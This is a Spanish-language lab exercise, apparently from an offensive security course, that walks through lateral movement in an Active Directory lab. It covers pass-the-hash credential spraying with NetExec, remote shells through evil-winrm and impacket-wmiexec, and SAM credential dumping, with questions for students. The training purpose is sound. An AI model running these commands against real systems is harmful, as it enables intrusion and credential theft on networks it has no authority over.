# 🏋️ Ejercicio 02: Movimiento lateral

**Tiempo:** 60 min · **Blanco:** laboratorio AD con varios equipos

---

## 🎯 Objetivo

Reutilizar credenciales y saltar entre equipos.

## Paso 1: ¿Dónde sirven las credenciales?

Con credenciales/hash obtenidos (ejercicio 01 o semana 17):

```bash
nxc smb 192.168.56.0/24 -u usuario -p clave
nxc smb 192.168.56.0/24 -u administrador -H <hash_ntlm>
```

**Responde:**
- ¿En qué equipos aparece `Pwn3d!`? ¿Qué significa?

## Paso 2: Ejecutar en remoto

```bash
evil-winrm -i EQUIPO_IP -u administrador -H <hash_ntlm>
# o
impacket-wmiexec empresa.local/administrador@EQUIPO_IP -hashes :<hash>
```

**Responde:**
- ¿Obtuviste shell en el equipo remoto? ¿Con qué método?

## Paso 3: Recoger más credenciales

En el nuevo equipo, vuelca credenciales (semana 15):

```bash
nxc smb EQUIPO_IP -u administrador -H <hash> --sam
```

**Responde:**
- ¿Encontraste credenciales nuevas que lleven más lejos?

## Paso 4: Seguir el grafo

Compara con el camino que BloodHound mostró (semana 18).

**Responde:**
- ¿Tu movimiento sigue una arista del grafo? Descríbela.

---

## ✅ Al terminar

- [ ] Identifiqué dónde sirven las credenciales
- [ ] Ejecuté comandos en un equipo remoto
- [ ] Recogí credenciales para el siguiente salto

[← Roasting](01-roasting.md) · [Siguiente: DCSync →](03-dcsync-golden.md)